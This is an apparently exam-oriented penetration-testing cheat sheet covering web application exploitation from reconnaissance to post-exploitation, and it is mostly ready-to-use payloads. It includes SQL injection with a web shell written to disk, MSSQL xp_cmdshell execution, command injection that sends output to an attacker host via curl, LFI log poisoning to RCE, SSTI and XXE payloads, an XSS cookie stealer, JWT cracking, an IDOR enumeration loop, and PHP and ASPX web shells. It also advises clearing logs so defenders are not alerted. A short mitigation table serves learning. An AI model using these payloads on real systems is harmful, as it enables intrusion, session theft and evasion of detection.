# 🔄 00_WEB_FLOW
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WEB_HUB]]

> [!ABSTRACT] Goal
> Identify and exploit web application vulnerabilities following the OWASP Top 10 methodology. Test all inputs, headers, cookies, and API endpoints to achieve maximum impact (RCE, Account Takeover, Data Exfiltration).

> [!CAUTION] Rule
> **⚠️ Always use Burp Suite as a proxy while testing web apps.** Every request matters. Intercept, analyze, and manipulate everything.

---

## 📋 Overview

Web application testing requires a systematic approach to ensure no attack vector is missed. The methodology flows from passive/active fingerprinting to injection testing, access control verification, and business logic abuse. 

---

## ⚙️ Phase 1: Setup, Fingerprinting & Discovery

### Burp Suite Workflow
> [!INFO] Core Workflow
> 1. **Proxy:** Configure Browser → `127.0.0.1:8080`. Install Burp CA cert for HTTPS.
> 2. **Target/Scope:** Spider/crawl the application.
> 3. **Repeater:** Manually test and manipulate individual requests.
> 4. **Intruder:** Brute force directories, fuzz parameters, and enumerate IDs.
> 5. **Logger:** Monitor all background and intercepted traffic.

### Tech Stack & Directory Enumeration
```bash
# Identify technologies and headers
whatweb http://172.16.5.25
curl -I http://172.16.5.25            
curl http://172.16.5.25/robots.txt    # Disallowed paths = interesting paths

# Directory & File enumeration
gobuster dir -u http://172.16.5.25 -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -x php,html,js,txt,bak,old,zip -o dirs.txt
ffuf -u http://172.16.5.25/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302 -o ffuf.txt

# Virtual host enumeration
gobuster vhost -u http://172.16.5.25 -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain

# JS file analysis (often contains API keys, endpoints, secrets)
python3 linkfinder.py -i http://172.16.5.25 -d -o results.html
```

### CMS & API Discovery
```bash
# WordPress
wpscan --url http://172.16.5.25 --enumerate u,p,t,vp,vt --api-token <TOKEN> -o wpscan.txt
# Manual: /wp-login.php, /wp-admin/, /xmlrpc.php, /wp-content/uploads/

# Joomla & Drupal
joomscan -u http://172.16.5.25 -ec
droopescan scan drupal -u http://172.16.5.25 -t 8
# Manual: /administrator, /configuration.php, /CHANGELOG.txt, /node/1

# Magento
php magescan.phar scan:run http://172.16.5.25
# Manual: /admin, /app/etc/local.xml, /app/etc/env.php

# API & GraphQL Discovery
ffuf -u http://172.16.5.25/api/v1/FUZZ -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt
curl -X POST http://172.16.5.25/graphql -H "Content-Type: application/json" -d '{"query":"{ __schema { types { name } } }"}'
```

---

## 💥 Phase 2: Exploitation (Injection & Execution)

### 💉 SQL Injection (SQLi)
> [!EXAMPLE] Manual Detection & UNION Exploitation
> ```sql
> # Basic detection (inject into GET, POST, cookies, headers)
> ' OR 1=1--      |    " OR "1"="1
> '; WAITFOR DELAY '0:0:5'--    # MSSQL time-based
> ' OR SLEEP(5)--               # MySQL time-based
> 
> # UNION Step 1: Find columns
> ' ORDER BY 1--   (increment until error)
> # UNION Step 2: Find output column
> ' UNION SELECT 'a',NULL,NULL--
> # UNION Step 3: Extract data
> ' UNION SELECT NULL,username,password FROM users--
> ' UNION SELECT NULL,table_name,NULL FROM information_schema.tables--
> 
> # DB Specifics
> ' UNION SELECT NULL,load_file('/etc/passwd'),NULL--          # MySQL File read
> ' UNION SELECT NULL,'<?php system($_GET["c"]); ?>',NULL INTO OUTFILE '/var/www/html/shell.php'-- # MySQL Write shell
> '; EXEC xp_cmdshell('whoami')--                              # MSSQL RCE
> ```

> [!EXAMPLE] Automated with sqlmap
> ```bash
> sqlmap -u "http://172.16.5.25/page.php?id=1" --dbs
> sqlmap -r request.txt --dbs --batch --random-agent --proxy=http://127.0.0.1:8080
> ```
> [!CHECK] Crucial sqlmap flags
> `--risk=3 --level=5` (Aggressive) | `--os-shell` (RCE) | `--technique=BEUSTQ` (All) | `--tamper=space2comment,between,randomcase` (WAF Bypass) | `--dbms=mysql` (Speed up) | `--flush-session`

### 💻 OS Command Injection
```bash
# Indicators: ping, traceroute, whois, dig, file conversion, image processing
# Operators: ; id | id || id && id `id` $(id)

# Blind Command Injection (Out-of-Band)
; ping -c 4 172.16.5.200    # Check tcpdump on attacker
; sleep 5                    # Time-based
; curl http://172.16.5.200/?c=$(id)   # Exfiltrate via HTTP

# Filter bypasses
${IFS}id              # IFS as space
{l\s,-l,/}            # Brace expansion & escapes
```

### 📂 Local/Remote File Inclusion (LFI/RFI)
```http
# Path Traversal & Encoding
http://172.16.5.25/page.php?file=../../../../etc/passwd
http://172.16.5.25/page.php?file=..%2F..%2F..%2Fetc%2Fpasswd
http://172.16.5.25/page.php?file=../../etc/passwd%00  # Null byte (PHP < 5.3.4)

# PHP Wrappers
http://172.16.5.25/page.php?file=php://filter/convert.base64-encode/resource=index.php
http://172.16.5.25/page.php?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=
http://172.16.5.25/page.php?file=expect://id
```
> [!TIP] LFI to RCE Vectors
> 1. **Log Poisoning:** Inject `<?php system($_GET['cmd']); ?>` into User-Agent, then include `/var/log/apache2/access.log`.
> 2. **PHP Sessions:** Inject payload into a session variable, include `/var/lib/php/sessions/sess_<PHPSESSID>`.
> 3. **/proc/self/fd/:** Inject into any accessible file descriptor and include `/proc/self/fd/0`.

### 🌡️ Server-Side Template Injection (SSTI) & XXE
```bash
# SSTI Detection Polyglot: ${{<%['"}}%\.
# Jinja2 (Python): {{7*7}} -> {{cycler.__init__.__globals__.os.popen('id').read()}}
# Twig (PHP): {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
# Freemarker (Java): <#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id")}
# Tool: tplmap -u "http://172.16.5.25/?name=*" --os-shell
```
```xml
<!-- XXE Payloads -->
<!-- Basic File Read -->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>

<!-- Blind XXE (Out-of-Band via malicious.dtd) -->
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://172.16.5.200/malicious.dtd"> %xxe;]>
```

---

## 🎭 Phase 3: Client-Side & Session Exploitation

### 🎭 Cross-Site Scripting (XSS) & CORS
```html
<!-- XSS Payloads & Bypasses -->
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
<ScRiPt>alert(1)</sCrIpT>           <!-- Case variation -->
<script>alert`1`</script>           <!-- Backtick syntax -->

<!-- Cookie Stealer -->
<script>new Image().src='http://172.16.5.200/steal?c='+document.cookie</script>

<!-- Polyglot XSS -->
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```
```bash
# CORS Misconfiguration Testing
curl -H "Origin: https://attacker.com" -I http://172.16.5.25/api/data
# Look for: Access-Control-Allow-Origin: https://attacker.com + Allow-Credentials: true
# Bypasses: Origin: null | Origin: https://attacker-target.com | Origin: https://target.com.attacker.com
```

### 🔐 Authentication, JWT & 2FA Bypasses
```bash
# Brute force login & check for username enumeration (timing/size diffs)
hydra -L users.txt -P rockyou.txt http-post-form "/login:username=^USER^&password=^PASS^:Invalid credentials" -t 30

# JWT Attacks (jwt_tool)
python3 jwt_tool.py <JWT> -X a      # Algorithm "none" attack
python3 jwt_tool.py <JWT> -X k -pk public_key.pem  # RS256 to HS256 confusion
python3 jwt_tool.py <JWT> -C -d rockyou.txt        # Crack weak secret
hashcat -m 16500 <JWT> rockyou.txt
```
> [!CHECK] 2FA & Session Bypasses
> - **2FA:** Skip the step entirely (force browse to `/dashboard`), reuse old OTPs, use your own OTP on victim's account, or brute force 4-6 digit OTPs via `ffuf`.
> - **Session Fixation:** Get Session ID -> Login -> Check if Session ID changed. If not, it's vulnerable.
> - **Password Reset Poisoning:** Change `Host: attacker.com` header in reset request to generate a link pointing to your server.

---

## 🔗 Phase 4: Access Control & Logic Flaws

### 🔗 IDOR (Insecure Direct Object Reference)
```bash
# Map all object references (IDs, hashes, GUIDs) in URLs, POST bodies, headers
# Horizontal: /api/users/1234 -> /api/users/1235
# Vertical: /admin/user?id=1 -> try other IDs as low-priv user
# Header IDOR: X-User-ID: 1234 -> 1

# Mass IDOR enumeration script
for i in $(seq 1 500); do
  curl -s -H "Cookie: session=<token>" "http://172.16.5.25/api/user/$i" | grep -v "Access Denied"
done
```

### 📤 File Upload Bypasses
```bash
# 1. Extension Bypass: shell.php5, .phtml, .phar, .pHp
# 2. Double Extension: shell.php.jpg, shell.jpg.php
# 3. Null Byte (Old PHP): shell.php%00.jpg
# 4. Content-Type: Change to image/jpeg in Burp
# 5. Magic Bytes: Add GIF89a; or \xFF\xD8\xFF\xE0 before PHP code
# 6. Polyglot: exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg -o shell.php.jpg
# 7. .htaccess (Apache): Upload `AddType application/x-httpd-php .jpg`, then upload shell.jpg
```

### 🌐 SSRF & WebSockets
```bash
# SSRF: Probe internal network, AWS metadata (169.254.169.254)
http://172.16.5.25/api/fetch?url=http://127.0.0.1/
http://172.16.5.25/api/fetch?url=http://0.0.0.0/
http://172.16.5.25/api/fetch?url=http://[::1]/
# Gopher to Redis: url=gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A

# WebSockets (wscat)
wscat -c ws://172.16.5.25/ws
# Test for Cross-Site WebSocket Hijacking (CSWSH) if no CSRF token on handshake
```

---

## 🧠 Phase 5: Post-Exploitation & Cleanup

### Web Shell Persistence & Cleanup
```bash
# Minimal PHP Web Shells
<?php system($_GET['c']); ?>           # GET parameter
<?php system($_POST['c']); ?>          # POST parameter (harder to detect in logs)

# ASPX Web Shell
<% Response.Write(CreateObject("WScript.Shell").Exec(Request.QueryString("cmd")).StdOut.ReadAll()) %>
```
> [!CAUTION] Cleanup
> If you used **LFI Log Poisoning**, ensure you clear or revert the `/var/log/apache2/access.log` or SSH auth logs, as gigabytes of PHP payload logs will crash the service and alert defenders. Delete any test files uploaded via File Upload vulns.

---

## 🗺️ Exam Mental Model

```text
Web App Testing Flow
 ├── Discovery ➔ Burp Proxy ➔ Dirb/Vhost ➔ JS Analysis ➔ CMS/API Scanners
 ├── Injection ➔ SQLi (sqlmap/UNION) ➔ OS Cmd (Blind/OOB) ➔ SSTI ➔ XXE
 ├── File/Access ➔ LFI (Wrappers/Logs) ➔ File Upload (Magic/.htaccess) ➔ IDOR
 ├── Client/Session ➔ XSS (DOM/Blind) ➔ CSRF ➔ CORS ➔ JWT (None/Crack)
 └── Logic/Server ➔ SSRF (AWS/Gopher) ➔ Auth Bypass (2FA/Reset) ➔ WebSockets
```

---

## 🛡️ Defensive Perspective

| Vulnerability | Detection (WAF/Logs) | Mitigation |
|---|---|---|
| **SQLi / OS Cmd** | WAF signatures, DB error logs, unusual shell executions. | Parameterized queries (Prepared Statements), strict input validation, avoid `system()`. |
| **XSS / CSRF** | Reflected scripts in logs, missing CSRF token errors. | Context-aware output encoding, Content-Security-Policy (CSP), Anti-CSRF tokens, SameSite cookies. |
| **LFI / File Upload** | Directory traversal patterns (`../`), unexpected file executions. | Chroot/jail environments, allow-list file extensions, strip EXIF/Magic bytes, disable PHP wrappers. |
| **SSRF / IDOR** | Internal IP requests in app logs, unauthorized object access. | Allow-list outbound domains, implement strict object-level authorization checks (BOLA). |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **Burp is Mandatory:** Never test a web app without Burp Suite intercepting traffic. Background requests and hidden API calls are where the real vulnerabilities hide.
> 2. **JS Files are Goldmines:** Always use `LinkFinder` or manually review `.js` files. They frequently contain hidden API endpoints, developer comments, and hardcoded secrets.
> 3. **LFI is rarely just file read:** Always immediately attempt to escalate LFI to RCE via PHP wrappers, log poisoning, or PHP session inclusion.
> 4. **Check the "Unhappy Paths":** Don't just test valid inputs. Test what happens when you send XML to a JSON endpoint, change HTTP methods (GET to PUT), or manipulate headers (Host, X-Forwarded-For).

---

## 🔗 Related Topics
- [[🔄 Enum_flow]]
- [[🛠️ 03_Service_Enumeration]]
- [[🔭 AD-General-Enumeration]]
- [[🔄 00_PIVOT_WORKFLOW]]

---

## 🧪 Practice
- [ ] Exploit a blind SQL injection manually using time-based payloads (`SLEEP()`), then automate it with `sqlmap`.
- [ ] Achieve RCE via LFI by poisoning the Apache `access.log` file via the User-Agent header.
- [ ] Bypass a file upload filter using Magic Bytes and an `.htaccess` configuration file.
- [ ] Crack a weak JWT secret using `hashcat` and forge an admin token.
- [ ] Exploit an IDOR vulnerability by writing a bash loop to enumerate and download 500 hidden invoices.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WEB_HUB]]  ·  Manual home → [[README]]

